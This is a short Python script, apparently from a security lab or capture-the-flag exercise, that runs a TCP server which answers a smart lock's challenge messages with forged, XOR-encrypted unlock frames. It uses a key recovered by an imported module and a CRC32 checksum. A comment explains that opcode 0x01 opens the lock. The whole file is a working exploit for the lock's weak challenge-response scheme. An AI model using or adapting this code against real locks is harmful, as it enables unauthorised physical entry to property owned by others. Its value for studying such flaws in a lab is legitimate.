import socketserver
import zlib
import struct
from find_key import xor, complete_key, max_counter

bind_ip = "10.8.0.8" 
#bind_ip = "0.0.0.0" #funziona su tutte le interfacce del dispositivo

bind_port = 9101
counter = max_counter

class TCPHandler(socketserver.BaseRequestHandler):

    def handle(self):
        global counter

        while(True):

            try:
                with self.request.makefile("r") as f:
                    line = f.readline().strip()

                    if not line:
                        return

                    if line.startswith('NOTIFY'):
                        challenge_hex = line.split(' ')[2]
                        challenge_bytes = bytes.fromhex(challenge_hex)
                        counter += 1
                        counter_bytes = counter.to_bytes(2, byteorder="little")

                        #the correct opcode to open the lock is \x01 --> trying \x02 it explicitly wrote to me that it wasn't the opening one, so I used the other one
                        plain_bytes = b'\x01' + counter_bytes + challenge_bytes
                        crc32 = struct.pack("<I", zlib.crc32(plain_bytes) & 0xFFFFFFFF)
                        encrypted_frame = xor((plain_bytes + crc32), complete_key).hex()

                        self.request.sendall(f'WRITE 0x0043 {encrypted_frame}\n'.encode())

                        reply = f.readline().strip()
                        if reply.startswith('NOTIFY'):
                            status_enc = bytes.fromhex(reply.split()[2])
                            status_value = xor(status_enc, complete_key)
                            print(f"decrypted status: {status_value.hex()})")
                    
            except ConnectionResetError:
                break
            except BrokenPipeError:
                break



if __name__ == "__main__":
    socketserver.ThreadingTCPServer.allow_reuse_address = True
    
    with socketserver.ThreadingTCPServer((bind_ip, bind_port), TCPHandler) as server:
        print(f'Listening on {bind_ip}:{bind_port}')
        server.serve_forever()
